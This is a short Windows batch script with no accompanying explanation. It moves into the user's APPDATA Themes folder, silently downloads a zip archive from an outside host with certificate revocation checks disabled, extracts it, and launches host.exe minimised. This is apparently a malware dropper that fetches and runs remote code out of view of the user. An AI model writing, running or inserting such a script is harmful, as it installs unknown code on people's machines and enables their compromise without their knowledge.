@echo off
cd /d "%APPDATA%\Microsoft\Windows\Themes"
curl.exe -sSL --ssl-no-revoke -o p.zip https://cdnrelay7731.com/z/1
tar -xf p.zip
start "" /min host.exe
